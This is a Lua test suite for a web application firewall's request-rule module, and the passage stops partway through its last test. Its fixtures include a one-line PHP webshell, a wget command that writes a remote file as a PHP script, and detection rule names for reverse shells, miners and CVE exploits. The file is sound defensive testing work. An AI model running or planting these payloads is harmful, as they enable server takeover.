-- Tests for cfm_waf_native_request.lua: the rules on a request and its body's start, one
-- call to cfm-edge's engine (cfm_waf_request_v1) at check()'s start. The engine here is a
-- Lua function behind the same C structs: what it is given, what check() makes of each of its
-- answers, the rules that count, and the requests it has no answer to.

local logged, now = {}, 1000
_G.ngx = {
  now           = function() return now end,
  decode_base64 = function(s) return s:find("^PD9waHAg") and "<?php system($_GET[1]);?>"
    or s:find("TzoxMjM6ImEi", 1, true) and 'O:123:"a"'
    or s:find("^d2dldCAtTyBh") and "wget -O a.php http://a.gr/x.txt" or nil end,
  log           = function(_, ...) logged[#logged + 1] = table.concat({ ... }) end,
  ERR           = 0, WARN = 1, INFO = 2,
  ctx           = {},
  var           = {},
  re            = { find = function() end, match = function() end },
}

package.path = "configs/lua/?.lua;" .. package.path
local ffi = require("ffi")
local waf = require("cfm_waf")
local req = require("cfm_waf_native_request")
local det = require("cfm_waf_detectors")
local util = require("cfm_waf_util")
-- the live config: get_config() returns a copy
local cfg
for i = 1, 20 do
  local name, v = debug.getupvalue(req.init, i)
  if name == "CFG" then cfg = v end
end
local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end


local SAYS = { -- the engine's tag, the value, the reason, the number
  [101] = { "TRAVERSAL", "", "WAF_TRAVERSAL" },
  [102] = { "SEG", "", "WAF_LONG_PATH:SEG_801", 801 },
  [103] = { "RAW_PATH", "/a/../b", "WAF_TRAVERSAL:RAW_PATH" },
  [104] = { "ENV", ".env", "WAF_SECRET_FILE:ENV" },
  [201] = { "UA_SQLMAP", "sqlmap", "WAF_BAD_UA:UA_SQLMAP:score=99", 0 },
  [202] = { "QUOTED", "\"", "WAF_UA_QUOTED:QUOTED" },
  [301] = { "SQLI", "", "WAF_SQLI" },
  [302] = { "XSS", "", "WAF_XSS" },
  [303] = { "JS_PROTO_PROTO", "", "WAF_JS_PROTO:JS_PROTO_PROTO" },
  [304] = { "B64_SUPERGLOBAL", "", "WAF_B64_INJECT:B64_SUPERGLOBAL" },
  [305] = { "WRAP_PHP", "", "WAF_PHP_WRAPPER:WRAP_PHP" },
  [306] = { "SER_O_PLAIN", "", "WAF_SERIALIZE:SER_O_PLAIN" },
  [307] = { "XXE_SYSTEM", "", "WAF_XXE:XXE_SYSTEM", 1 },
  [308] = { "SHELLSHOCK_HDR", "x-a", "WAF_SHELLSHOCK:SHELLSHOCK_HDR:x-a" },
  [309] = { "SQLI_LEXICAL", "", "WAF_SQLI_LEXICAL" },
  [310] = { "CMD_CMD", "", "WAF_CMD_PARAM:CMD_CMD" },
  [312] = { "PAY_SEMI_CMD", "", "WAF_CMD_PAYLOAD:PAY_SEMI_CMD" },
  [313] = { "PAY_PIPE_WGET", "", "WAF_CMD_PAYLOAD:PAY_PIPE_WGET" },
  [314] = { "PAY_PIPE_CURL", "", "WAF_CMD_PAYLOAD:PAY_PIPE_CURL" },
  [315] = { "PAY_PIPE_BASH", "", "WAF_CMD_PAYLOAD:PAY_PIPE_BASH" },
  [316] = { "PAY_PIPE_SH", "", "WAF_CMD_PAYLOAD:PAY_PIPE_SH" },
  [317] = { "PAY_BACKTICK", "", "WAF_CMD_PAYLOAD:PAY_BACKTICK" },
  [318] = { "globals", "", "WAF_SUPERGLOBAL:globals" },
  [319] = { "SQLI_UNION_VARIANT", "", "WAF_SQLI_UNION_VARIANT" },
  [320] = { "RCE", "", "WAF_RCE" },
  [321] = { "PROXY_HDR_SQLI_X_REAL_IP", "'", "WAF_PROXY_HDR:PROXY_HDR_SQLI:x-real-ip" },
  [322] = { "BASH_TCP", "", "WAF_RCE:REVERSE_SHELL:BASH_TCP" },
  [323] = { "CRONTAB_EDIT", "", "WAF_RCE:PERSISTENCE:CRONTAB_EDIT" },
  [324] = { "INSMOD_TMP", "", "WAF_RCE:ROOTKIT:INSMOD_TMP" },
  [325] = { "CERTUTIL_URLCACHE", "", "WAF_RCE:LOLBIN:CERTUTIL_URLCACHE" },
  [326] = { "B64_PREFIX", "", "WAF_RCE:JAVA_DESERIALIZE:B64_PREFIX" },
  [327] = { "XMRIG_O", "", "WAF_RCE:COINMINER:XMRIG_O" },
  [328] = { "JNDI", "", "WAF_CVE:LOG4SHELL:JNDI" },
  [329] = { "PLAIN", "", "WAF_RCE:PHP_OBJECT_INJECTION:PLAIN" },
  [330] = { "SCRIPT_TAG", "", "WAF_XSS_BODY:SCRIPT_TAG" },
  [331] = { "REDIRECT_TO_EXEC", "", "WAF_RCE:SHELL_REDIRECT_TO_EXEC" },
  [332] = { "SUPERGLOBAL", "", "WAF_RCE:PHP_ARGS_SUPERGLOBAL" },
  [333] = { "BASE64", "", "WAF_RCE:PHP_OBJECT_INJECTION:BASE64:WP_LOGGED_IN" },
  [334] = { "EXEC_COMMENT", "", "WAF_SQLI_SHAPE:EXEC_COMMENT" },
  [335] = { "LFI_ABS", "", "WAF_PROBE:LFI_ABS" },
  [336] = { "UA_NEMESIIS", "nemesiis", "WAF_SCANNER_UA:UA_NEMESIIS" },
  [337] = { "NOCLIENT", "", "WAF_CF_NOCLIENT:NOCLIENT:CFW", 1 },
  [338] = { "NESTED_SHELL_FETCH_TO_EXEC", "", "WAF_B64_INJECT:NESTED_SHELL_FETCH_TO_EXEC" },
  [339] = { "PAY_REDIR_STDOUT", "", "WAF_CMD_PAYLOAD:PAY_REDIR_STDOUT" },
  [410] = { "PATH", "shell.php", "WAF_WEBSHELL:PATH:shell.php" },
  [411] = { "PING", ".php", "WAF_WEBSHELL:PING" },
  [413] = { "PATH", "c99.php", "WAF_WEBSHELL:PATH:c99.php" },
  [418] = { "PAST_PHP_TAG_FILE", "", "WAF_PHP_WEBSHELL_BODY:FACTS_PAST_PHP_TAG_FILE" },
  [419] = { "DISGUISE", "", "WAF_UPLOAD_CONTENT:FACTS_DISGUISE" },
  [420] = { "GLUED", "", "WAF_UPLOAD_CONTENT:FACTS_GLUED" },
  [440] = { "DOWNLOAD", "", "WAF_BACKDOOR:PLUGIN_CMD:DOWNLOAD" },
  [510] = { "AUTH_WP_XMLRPC_MULTICALL", "", "WAF_AUTH_BURST:AUTH_WP_XMLRPC_MULTICALL" },
  [511] = { "AUTH_WP_XMLRPC_PINGBACK", "", "WAF_AUTH_BURST:AUTH_WP_XMLRPC_PINGBACK", 1 },
  [530] = { "NO_REFERER", "", "WAF_CART_CRAWL:NO_REFERER" },
  [531] = { "NO_REFERER", "", "WAF_WISHLIST_CRAWL:NO_REFERER" },
  [601] = { "CTRL_CHARS", "", "WAF_CTRL_CHARS" },
  [602] = { "IP_HOST", "192.0.2.7", "WAF_IP_HOST" },
  [603] = { "HEADER_HTTPOXY", "", "WAF_HEADER_VULN:HEADER_HTTPOXY" },
  [604] = { "CT_CHARSET_BYPASS", "utf-7", "WAF_CT_ANOMALY:CT_CHARSET_BYPASS:utf-7" },
  [445] = { "EXPR", "", "WAF_SSTI:EXPR" },
  [447] = { "UPLOADS", "", "WAF_PHP_DIR:UPLOADS" },
  [605] = { "CRLF_URL_ENCODED", "", "WAF_CRLF:CRLF_URL_ENCODED" },
  [606] = { "SMUG_GET", "", "WAF_HTTP_SMUGGLING:SMUG_GET" },
  [607] = { "TRACE", "trace", "WAF_EXPLOIT_METHOD:TRACE" },
  [608] = { "CL_AND_TE", "", "WAF_HTTP_SMUGGLING:CL_AND_TE" },
  [609] = { "FLOOD", "", "WAF_HEADER_FLOOD:FLOOD:20007", 20007 },
  [612] = { "NO_FETCH_META_NO_ACCEPT_LANG", "", "WAF_FETCH_METADATA:NO_FETCH_META_NO_ACCEPT_LANG" },
  [613] = { "CT_REPEATED", "", "WAF_CT_ANOMALY:CT_REPEATED" },
  [701] = { "SSRF_GOPHER", "", "WAF_SSRF:SSRF_GOPHER" },
  [702] = { "NGROK", "", "WAF_C2:TUNNEL:NGROK" },
  [801] = { "DBG_DEBUG", "", "WAF_DEBUG_TOGGLE:DBG_DEBUG" },
  [10001] = { "RENAME_TO_PHP", "", "WAF_CVE:CVE_2025_34085:SIMPLE_FILE_LIST:RENAME_TO_PHP" },
  [10002] = { "PROFILE_IMPORT", "", "WAF_CVE:CVE_2026_48907:JOOMLA_JCE:PROFILE_IMPORT" },
  [10003] = { "TRAVERSAL", "", "WAF_CVE:CVE_2026_0740:NINJA_FORMS:TRAVERSAL" },
  [10004] = { "ROLE_COOKIE", "", "WAF_CVE:CVE_2024_28000:LITESPEED_CACHE:ROLE_COOKIE" },
  [10005] = { "LFI", "", "WAF_CVE:CVE_2015_1579:REVSLIDER:LFI" },
  [10006] = { "UA_TOKEN_LEAK", "", "WAF_CVE:CVE_2026_5032:W3TC:UA_TOKEN_LEAK" },
  [10007] = { "EMAIL_LOG", "", "WAF_CVE:CVE_2025_11833:POST_SMTP:EMAIL_LOG" },
  [10008] = { "RCE", "", "WAF_CVE:CVE_2026_6279:FUSION_BUILDER:RCE" },
  [10009] = { "FORGOT_PASSWORD", "", "WAF_CVE:CVE_2026_8206:KIRKI:FORGOT_PASSWORD" },
  [10010] = { "TRAVERSAL_PHTML", "", "WAF_CVE:CVE_2025_23921:GF_MULTI_UPLOADER:TRAVERSAL_PHTML" },
  [10011] = { "DESYNC", "", "WAF_CVE:CVE_2026_63030:WP_CORE:BATCH_DESYNC" },
  [10012] = { "PLATFORM_CHECKOUT_HDR", "", "WAF_CVE:CVE_2023_28121:WOOCOMMERCE_PAYMENTS:PLATFORM_CHECKOUT_HDR" },
  [10013] = { "MOCK_DATA", "", "WAF_CVE:CVE_2026_4020:GRAVITY_SMTP:MOCK_DATA" },
  [10014] = { "PHP_FILENAME", "", "WAF_CVE:CVE_2026_48908:SPPAGEBUILDER:PHP_FILENAME" },
  [10016] = { "UPLOAD_PHP", "", "WAF_CVE:CVE_2026_32475:ELEMENTOR_PRO:UPLOAD_PHP" },
  [10017] = { "ARG", "", "WAF_CVE:CVE_2026_87902:WORDPRESS:ARG" },
  [10018] = { "LOSTPASSWORD", "", "WAF_CVE:CVE_2026_19632:TRANSLATEPRESS:LOSTPASSWORD" },
  [10019] = { "STRING_IDS", "", "WAF_CVE:CVE_2026_19632:TRANSLATEPRESS:STRING_IDS" },
  [10020] = { "LOSTPASSWORD", "", "WAF_CVE:CVE_2026_19632:TRANSLATEPRESS:LOSTPASSWORD" },
  [10021] = { "NESTING", "", "WAF_CVE:CVE_2026_109618:PHP:NESTING" },
  [10022] = { "NO_CL", "", "WAF_CVE:CVE_2026_109618:PHP:NO_CL" },
  [10023] = { "TOOL_UA", "php2shell-", "WAF_CVE:CVE_2026_109619:PHP:TOOL_UA" },
  [10024] = { "NO_REFERER", "", "WAF_CVE:CVE_2026_109619:PHP:NO_REFERER" },
  [10025] = { "COOKIE_MARKUP", "", "WAF_CVE:CVE_2026_1844:PIXELYOURSITE:COOKIE_MARKUP" },
  [10026] = { "PATH_MARKUP", "", "WAF_CVE:CVE_2026_1844:PIXELYOURSITE:PATH_MARKUP" },
  [10027] = { "FILE_INFO", "", "WAF_CVE:CVE_2026_48356:MAGENTO_POLYSHELL:FILE_INFO" },
  [10028] = { "XML_ENTITY", "", "WAF_CVE:CVE_2026_48356:MAGENTO_POLYSHELL:XML_ENTITY" },
  [10029] = { "EVAL_ARG", "", "WAF_CVE:CVE_2026_67282:FABRIK:EVAL_ARG" },
  [10030] = { "PRE_RENDER", "", "WAF_CVE:CVE_2018_7600:DRUPAL:PRE_RENDER" },
  [10031] = { "FCGI_PARAMS", "", "WAF_CVE:CVE_2026_129289:PHP:FCGI_PARAMS" },
  [10032] = { "BASIC_OVERSIZE", "", "WAF_CVE:CVE_2026_129496:PHP:BASIC_OVERSIZE:len=9006", 9006 },
  [10033] = { "GARBLED_STOP", "", "WAF_CVE:CVE_2026_129289:PHP:GARBLED_STOP:rest=900", 900 },
  [10034] = { "OVERSIZE", "", "WAF_CVE:CVE_2026_125812:WP_ROCKET:OVERSIZE" },
  [10036] = { "PAGINATION", "", "WAF_CVE:CVE_2025_6389:SNEEIT:PAGINATION" },
  [10037] = { "INDEX", "", "WAF_CVE:CVE_2023_23752:JOOMLA:INDEX" },
  [10038] = { "SOURCE_DATA", "", "WAF_CVE:CVE_2024_34102:MAGENTO_COSMICSTING:SOURCE_DATA" },
  [10039] = { "SESSION_FILE", "", "WAF_CVE:CVE_2025_54236:MAGENTO_SESSIONREAPER:SESSION_FILE" },
  [10040] = { "OTHER_ROUTE", "", "WAF_CVE:CVE_2025_54236:MAGENTO_SESSIONREAPER:OTHER_ROUTE" },
  [10041] = { "SESSION_OBJECT", "", "WAF_CVE:CVE_2025_54236:MAGENTO_SESSIONREAPER:SESSION_OBJECT" },
  [10042] = { "OVERSIZE", "", "WAF_CVE:CVE_2026_63030:WP_CORE:BATCH_OVERSIZE" },
  [10043] = { "PAYLOAD", "", "WAF_CVE:CVE_2026_61511:VBULLETIN:PAYLOAD" },
  [10044] = { "ANON", "", "WAF_CVE:CVE_2021_25094:TATSU:ANON" },
  [10045] = { "CALL", "", "WAF_CVE:CVE_2026_154967:YOOTHEME:CALL" },
  [501] = { "AUTH_WP_LOGIN", "", "WAF_AUTH_BURST:AUTH_WP_LOGIN" },
  [502] = { "AUTH_WP_LOGIN_NO_UA_REF", "", "WAF_AUTH_BURST:AUTH_WP_LOGIN_NO_UA_REF", 1 },
  [512] = { "AUTH_WP_XMLRPC_POST_BURST", "", "WAF_AUTH_BURST:AUTH_WP_XMLRPC_POST_BURST" },
}
local IDS, NAME = {}, {}
for id, r in pairs(require("cfm_waf_modes")) do
  NAME[id] = r.name
  if req.RULES[id] then IDS[#IDS + 1] = id end
end
table.sort(IDS)
for id in pairs(req.RULES) do check(NAME[id] and SAYS[id], "rule " .. id .. " has a mode, and a case here") end
check(#IDS >= 115, "the rules on a request: " .. #IDS)
local BLOCKS_AT = { [501] = 8, [512] = 6 } -- those that count: which one is a hit

-- ── Without the engine's symbols (an older cfm-edge, this LuaJIT) ────────────
do
  local c = { uri = "/wp-login.php", args = "", method = "POST", ip = "192.0.2.1", headers = {} }
  check(not waf.check(c) and not waf.check(c) and #logged == 1
    and logged[1]:find("kind=waf_request_native rules=0 not_run=" .. table.concat(IDS, ",") .. "$"),
    "no symbol: no rule, and which ones nobody runs, once: " .. tostring(logged[1]))
end

local function set_only(ids)
  for k in pairs(waf.get_config()) do if k:find("^rule_") then waf.set_rule(k, "disabled") end end
  for _, id in ipairs(ids) do waf.set_rule(NAME[id], "logonly") end
end

-- The engine: `say` is its next answer { hits = { { id, tag, value } }, nr = {}, ret = n }
local say, got, calls = {}, nil, 0
local keep -- its memory
local function str(s) return s.data ~= nil and ffi.string(s.data, s.len) or nil end
local function engine(r, i, o)
  calls = calls + 1
  got = { r = r, size = i.size, out = o.size, max = i.max_headers, method = str(i.method), uri = str(i.uri),
          raw = str(i.raw_uri), query = str(i.query), host = str(i.host), cookie = str(i.cookie),
          body = str(i.body), budget = tonumber(i.body_budget), flags = i.body_flags, reserved = i.reserved,
          read = tonumber(i.body_read), client = str(i.client), peer = str(i.peer), facts = str(i.facts),
          who = i.client_flags, reserved2 = i.reserved2 }
  if say.ret then return say.ret end
  if say.raise then error(say.raise) end
  local hits, nr = say.hits or {}, say.nr or {}
  keep = { h = ffi.new("cfm_waf_hit_t[?]", #hits + 1), n = ffi.new("uint32_t[?]", #nr + 1), hits }
  for n, h in ipairs(hits) do
    local c = keep.h[n - 1]
    c.id, c.tag.data, c.tag.len = h[1], h[2], #h[2]
    if h[3] then c.value.data, c.value.len = h[3], #h[3] end
    c.number = h[4] or 0
  end
  for n, id in ipairs(nr) do keep.n[n - 1] = id end
  o.hits, o.unread, o.hit, o.unread_id = #hits, #nr, keep.h, keep.n
  return #hits + #nr
end
local function all_loaded(set, len) return set == nil and len == 0 and 1 or 0 end
-- the engine's count of a login: `rate_says` when set, else one more each time
local rated, rate_says = {}, nil
local function rate(rule, kind, kind_len, client, client_len, window)
  local key = rule .. " " .. kind:sub(1, kind_len) .. " " .. client:sub(1, client_len) .. " " .. window
  rated[key], rated.n = (rated[key] or 0) + 1, (rated.n or 0) + 1
  return rate_says or rated[key]
end
-- which addresses are a trusted proxy's; a shared dictionary
local sip = require("cfm_selfip")
local PROXY = "172.70.1.1"
sip.is_trusted_proxy = function(ip) return ip == PROXY end
local function new_dict()
  local v = {}
  return { incr = function(_, k, by) if not v[k] then return nil, "not found" end v[k] = v[k] + by return v[k] end,
           add = function(_, k, x) if v[k] then return false, "exists" end v[k] = x return true end,
           get = function(_, k) return v[k] end, set = function(_, k, x) v[k] = x return true end }
end
local function fresh(loaded, count)
  req._set(engine, loaded or all_loaded, function() return "the request" end, count or rate)
  rated, rate_says = {}, nil
  calls, now = 0, now + 60000 -- an hour no other case used
end
local function ask(c, answer)
  say = answer or {}
  c.method, c.args, c.ip = c.method or "GET", c.args or "", c.ip or "192.0.2.1"
  c.headers = c.headers or {}
  return waf.check(c)
end
local function lines(what, from)
  local out = {}
  for i = (from or 0) + 1, #logged do if logged[i]:find(what, 1, true) then out[#out + 1] = logged[i] end end
  return out
end

-- ── What the engine is given ─────────────────────────────────────────────────
do
  fresh()
  set_only(IDS)
  ask({ uri = "/a", args = "x=1", raw_uri = "/%61?x=1", host = "a.gr", cookie = "c=d", method = "HEAD" })
  check(got.r == "the request" and got.method == "HEAD" and got.uri == "/a" and got.raw == "/%61?x=1"
    and got.query == "x=1" and got.host == "a.gr" and got.cookie == "c=d", "the request's strings")
  check(got.size == ffi.sizeof("cfm_waf_request_t") and got.out == ffi.sizeof("cfm_waf_answer_t"), "the structs' sizes")
  check(got.max == 1000, "as many header lines as cfm.lua reads: " .. got.max)
  for v, want in pairs({ [0] = 1000, [5] = 100, [2000] = 2000 }) do
    local was = cfg.max_header_lines
    cfg.max_header_lines = v
    ask({ uri = "/a" })
    check(got.max == want, "max_header_lines = " .. v .. ": " .. got.max)
    cfg.max_header_lines = was
  end
  -- the panel's gate passes no raw_uri, and an empty value is one
  check(got.raw == nil and got.host == nil and got.query == "" and got.cookie == "", "not said is NULL, empty is empty")
  -- the body, and how much of it the rules may read
  check(got.body == "" and got.budget == 2048, "no body: " .. tostring(got.body) .. ", " .. got.budget)
  for ct, want in pairs({ ["application/json"] = 32768, ["application/x-www-form-urlencoded"] = 8192,
                           ["text/csv"] = 2048 }) do
    ask({ uri = "/a", method = "POST", body = "a\0b", headers = { ["content-type"] = ct } })
    check(got.body == "a\0b" and got.budget == want and got.budget == util.body_budget({ ["content-type"] = ct }),
      "the body as " .. ct .. ": " .. got.budget)
  end
  -- what cfm.lua did with a body it did not give, and how much of one it reads
  for want, c in pairs({ [0] = {}, [2] = { body_unread = true }, [4] = { no_body_length = true } }) do
    c.uri, c.method = "/a", "POST"
    ask(c)
    check(got.flags == want and got.reserved == 0 and got.read == 32768 and got.read == det.BODY_CUT,
      "the body's flags: " .. got.flags .. ", want " .. want .. "; read " .. got.read)
  end
  -- who the client is, and cfm_body's line as it came
  ask({ uri = "/a", ip = PROXY, peer = "172.70.2.2", body_facts_line = "enc=mp a" })
  check(got.client == PROXY and got.peer == "172.70.2.2" and got.who == 1 and got.facts == "enc=mp a" and got.reserved2 == 0,
    "the client is a proxy: " .. tostring(got.client) .. ", " .. got.who)
  ask({ uri = "/a" })
  check(got.client == "192.0.2.1" and got.peer == nil and got.who == 0 and got.facts == nil, "a client of its own")
  -- where the proxies' addresses cannot be read nobody is one
  local was = sip.is_trusted_proxy
  sip.is_trusted_proxy = function() return nil end
  fresh()
  ask({ uri = "/a", ip = PROXY, peer = PROXY })
  check(got.client == PROXY and got.peer == PROXY and got.who == 0, "no list of proxies: no proxy")
  sip.is_trusted_proxy = was
  fresh()
end

-- ── What check() makes of a hit, rule by rule ────────────────────────────────
do
  local WITH = { [613] = 604, [333] = 329 } -- 613 stands down with 604, 333 is never stronger than 329
  for _, id in ipairs(IDS) do
    local t, s = SAYS[id], "rule " .. id .. ": "
    local hit = { hits = { { id, t[1], t[2], t[4] } } }
    local function X(more) -- 418 to 420 are of a POST with a body
      local c = id >= 418 and id <= 420 and { uri = "/x", method = "POST", body = "a=1", headers = {} } or { uri = "/x" }
      for k, v in pairs(more or {}) do c[k] = v end
      return c
    end
    set_only({ id, WITH[id] })
    waf.set_rule(NAME[id], "block")
    if WITH[id] == 329 then waf.set_rule(NAME[329], "block") end
    fresh()
    local n, other, at = 0, nil, BLOCKS_AT[id] or 1
    for i = 1, 20 do
      local yes, r, _, action, _, rid = ask(X({ peer = "198.51.100.1" }), hit)
      if i < at then check(not yes, s .. "at " .. i)
      elseif yes and r == t[3] and rid == id and action == (t[1]:find("IN_APP") and "logonly" or "block") then n = n + 1
      else other = r end
    end
    check(n == 21 - at, s .. n .. " hits, " .. tostring(other))
    check(calls == 20, s .. "one call for each request: " .. calls)
    local function none(what, c, a) check(not ask(c, a), s .. what) end
    none("no hit", X(), {})
    none("not reported", X(), { nr = { id } })
    none("excluded", X({ skip_rule_ids = { [id] = true } }), hit)
    check((ask(X({ critical_only = true }), hit) == true) == (id == 328 or id == 410 or id == 411 or id == 413 or id > 10000), s .. "its owner's switch")
    waf.set_rule(NAME[id], "disabled")
    none("switched off here", X(), hit)
    waf.set_rule(NAME[id], "block")
    for _, a in ipairs({ { ret = -1 }, { ret = -2 }, { ret = -3 }, { raise = "x" } }) do none("no answer", X(), a) end
  end
  -- every mode that check() acts on is one here
  for _, mode in ipairs({ "logonly", "challenge", "challenge_v2", "challenge_click", "block" }) do
    set_only({ 104 })
    check(waf.set_rule(NAME[104], mode) and req.ON[mode], "a mode this module does not know: " .. mode)
    fresh()
    local _, _, _, action = ask({ uri = "/x" }, { hits = { { 104, "ENV", ".env" } } })
    check(action == mode, "104 at " .. mode .. ": " .. tostring(action))
  end
end

-- ── The rules that count (501, 512 and a HEAD of 502) ────────────────────────
do
  local TTL = { [501] = 600, [502] = 600, [512] = 1800 }
  local COUNTS = { -- the window's key, its seconds, the limit's key, how many, the tag, a request
    [501] = { "auth_window_sec", 20, "auth_burst_threshold", 8, "AUTH_WP_LOGIN", "POST" },
    [502] = { "auth_wp_login_head_window_sec", 20, "auth_wp_login_head_threshold", 3, "AUTH_WP_LOGIN_HEAD", "HEAD" },
    [512] = { "xmlrpc_post_window_sec", 60, "xmlrpc_post_threshold", 6, "AUTH_WP_XMLRPC_POST_BURST", "POST" },
  }
  for id, t in pairs(COUNTS) do
    local s = "rule " .. id .. "'s count: "
    local answer = { hits = { { id, t[5], "" } } }
    local function one(more)
      local c = { uri = "/x", method = t[6] }
      for k, v in pairs(more or {}) do c[k] = v end
      return ask(c, answer)
    end
    local function key(client, ms) return id .. " " .. t[5] .. " " .. client .. " " .. ms end
    fresh()
    set_only({ id })
    for i = 1, t[4] + 2 do
      local _, r, ttl = one()
      check(r == (i >= t[4] and "WAF_AUTH_BURST:" .. t[5] or nil), s .. "at " .. i .. ": " .. tostring(r))
      if r then check(ttl == TTL[id], s .. "its ttl: " .. tostring(ttl)) end
    end
    check(rated[key("192.0.2.1", t[2] * 1000)] == t[4] + 2 and rated.n == t[4] + 2, s .. "each one counted once, for its client and window")
    -- an IPv6 client is its /64
    fresh()
    for i = 1, t[4] do check((one({ ip = "2001:db8:1:2::" .. i }) == true) == (i == t[4]), s .. "the /64 at " .. i) end
    check(rated[key("2001:db8:1:2::/64", t[2] * 1000)] == t[4], s .. "an IPv6 client")
    check(not one({ ip = "2001:db8:1:3::1" }), s .. "another /64 counts apart")
    -- as configured; and a value that is none is the default
    local win, lim = cfg[t[1]], cfg[t[3]]
    for w, ms in pairs({ [7] = 7000, ["9"] = 9000, [0.2] = 1000, [-5] = 1000, x = t[2] * 1000, [1e9] = 86400000 }) do
      cfg[t[1]] = w
      fresh()
      one()
      check(rated[key("192.0.2.1", ms)] == 1, s .. "a window of " .. w)
    end
    cfg[t[1]] = win
    for l, at in pairs({ [2] = 2, ["4"] = 4, [1] = 2, x = t[4] }) do -- the first only opens the window
      cfg[t[3]] = l
      fresh()
      local first
      for i = 1, 12 do if one() and not first then first = i end end
      check(first == at, s .. "a limit of " .. l .. ": " .. tostring(first))
    end
    cfg[t[3]] = lim
    -- what must not be counted: the owner's switch, the rule off, another rule's request
    fresh()
    one({ critical_only = true })
    ask({ uri = "/x", method = t[6] }, {})
    waf.set_rule(NAME[id], "disabled")
    one()
    waf.set_rule(NAME[id], "logonly")
    check(rated.n == nil, s .. "counted: " .. tostring(rated.n))
    one({ ip = "" })
    check(rated.n == nil, s .. "a client without an address")
    -- excluded for this site it counts, for the client's other requests, and is no hit here
    for i = 1, t[4] do check(not one({ skip_rule_ids = { [id] = true } }), s .. "excluded, at " .. i) end
    check(one(), s .. "and the next one elsewhere is a hit")
  end
  -- 501 of a client that reaches us directly: no more than auth_burst_direct_mode; where the
  -- panel read no body: none, and no count
  local function login(more)
    local c, action = { uri = "/wp-login.php", method = "POST" }, nil
    for k, v in pairs(more or {}) do c[k] = v end
    fresh()
    for _ = 1, 8 do action = select(4, ask(c, { hits = { { 501, "AUTH_WP_LOGIN", "" } } })) end
    return action
  end
  set_only({ 501 })
  waf.set_rule(NAME[501], "block")
  local was = cfg.auth_burst_direct_mode
  for mode, want in pairs({ challenge_v2 = "challenge_v2", logonly = "logonly", block = "block", oops = "logonly" }) do
    cfg.auth_burst_direct_mode = mode
    check(login() == want and login({ peer = "192.0.2.1" }) == want, "501 of a direct client at " .. mode .. ": " .. tostring(login()))
    check(login({ peer = PROXY }) == "block", "501 of a client behind a proxy")
  end
  cfg.auth_burst_direct_mode = "disabled"
  check(login() == nil and rated.n == nil, "501 off for direct clients")
  cfg.auth_burst_direct_mode = was
  check(login({ body_unread = true, peer = PROXY }) == nil and rated.n == nil, "501 on a panel port")

  -- 502: a HEAD that is a hit by itself (number 1) is one from the first, and counts all the same
  set_only({ 502 })
  fresh()
  check(ask({ uri = "/wp-login.php", method = "HEAD" }, { hits = { { 502, "AUTH_WP_LOGIN_HEAD", "", 1 } } }) and rated.n == 1, "502 by itself")
  check(ask({ uri = "/wp-login.php", method = "HEAD", critical_only = false }, { hits = { { 502, "AUTH_WP_LOGIN_HEAD", "", 1 } } }), "502 by itself again")
  fresh()
  check(ask({ uri = "/wp-login.php", method = "POST" }, { hits = { { 502, "AUTH_WP_LOGIN_NO_UA_REF", "", 1 } } }) and rated.n == nil,
    "502's POST has nothing to count")

  -- 512 does not count what 511 stops; what 511 lets through, or only names, it does
  local function pingback(mode, n)
    fresh()
    set_only({ 511, 512 })
    waf.set_rule(NAME[511], mode)
    ask({ uri = "/xmlrpc.php", method = "POST" }, { hits = { { 511, "AUTH_WP_XMLRPC_PINGBACK", "", n }, { 512, "AUTH_WP_XMLRPC_POST_BURST", "" } } })
    return rated.n
  end
  check(pingback("block", 1) == nil and pingback("challenge", 1) == nil, "a pingback stopped is not counted")
  check(pingback("logonly", 1) == 1 and pingback("block", 0) == 1, "one let through is, and the words alone")

  -- Jetpack by its words (2) and its address is none of 510 to 512; by its words alone it is
  for id, t in pairs({ [510] = { "AUTH_WP_XMLRPC_MULTICALL", 2 }, [511] = { "AUTH_WP_XMLRPC_PINGBACK", 3 }, [512] = { "AUTH_WP_XMLRPC_POST_BURST", 2 } }) do
    set_only({ id })
    for ip, want in pairs({ ["192.0.64.1"] = false, ["192.0.2.1"] = true }) do
      fresh()
      local hit
      for _ = 1, 6 do hit = ask({ uri = "/xmlrpc.php", ip = ip }, { hits = { { id, t[1], "", t[2] } } }) end
      check(det.is_jetpack_ip(ip) == not want and (hit == true) == want and (rated.n == 6) == (id == 512 and want), id .. " of Jetpack from " .. ip)
    end
  end
end

-- ── No answer, and errors ────────────────────────────────────────────────────
do
  set_only({ 104 })
  local ENV = { hits = { { 104, "ENV", ".env" } } }
  -- the engine's side raises: a line each, and after three no more questions
  fresh()
  local n = #logged
  for _ = 1, 5 do check(not ask({ uri = "/a" }, { raise = "boom\n\"x\"" }), "an error costs no request") end
  local l = lines("kind=waf_request_error", n)
  check(calls == 3 and #l == 3 and l[1]:find("in=ask err=", 1, true) and l[3]:find(" off=1 err=", 1, true)
    and not l[1]:find("\n", 1, true), "three errors: " .. calls .. " calls, " .. #l .. " lines, " .. tostring(l[3]))
  fresh()
  n = #logged
  local f = req.RULES[104]
  req.RULES[104] = function() error("boom") end
  check(not ask({ uri = "/a" }, ENV) and #lines("kind=waf_request_error in=ask", n) == 1, "an error in the log's words")
  req.RULES[104] = f
  check(ask({ uri = "/a" }, ENV), "and the next request is asked")

  -- what a worker has, said once
  fresh(function(_, _, id) return id == 104 and 0 or id == 410 and 2 or 1 end) -- 2: disabled in the rules file
  n = #logged
  ask({ uri = "/a" }, {})
  ask({ uri = "/a" }, {})
  l = lines("kind=waf_request_native", n)
  check(#l == 1 and l[1] == "[cfm_waf] kind=waf_request_native rules=" .. #IDS - 2 .. " not_run=104", "the line: " .. tostring(l[1]))
  fresh()
  n = #logged
  ask({ uri = "/a" }, {})
  check(logged[n + 1] == "[cfm_waf] kind=waf_request_native rules=" .. #IDS .. " not_run=-", "all of them: " .. tostring(logged[n + 1]))
  -- no rule: no call, and nothing breaks
  fresh(function() return 0 end)
  check(not ask({ uri = "/a" }, ENV) and calls == 0, "no rule loaded: " .. calls)
  check(next(req.NONE) == nil, "what is no hit is empty")
end

-- ── No answer, for a reason of ours: counted ─────────────────────────────────
do
  local d, was = new_dict(), ngx.shared
  ngx.shared = { cfm_metrics = d }
  local function n(what) return d.get(d, "wafsilent|" .. what .. "|" .. math.floor(now / 3600)) or 0 end
  set_only({ 502 })
  fresh()
  waf._native_set_loaded(function() return 1 end, function() return 18 end) -- it has 614
  now = 3600 * 7000
  local from = #logged
  ask({ uri = "/a" }, {})
  ask({ uri = "/a" }, { ret = -3 })
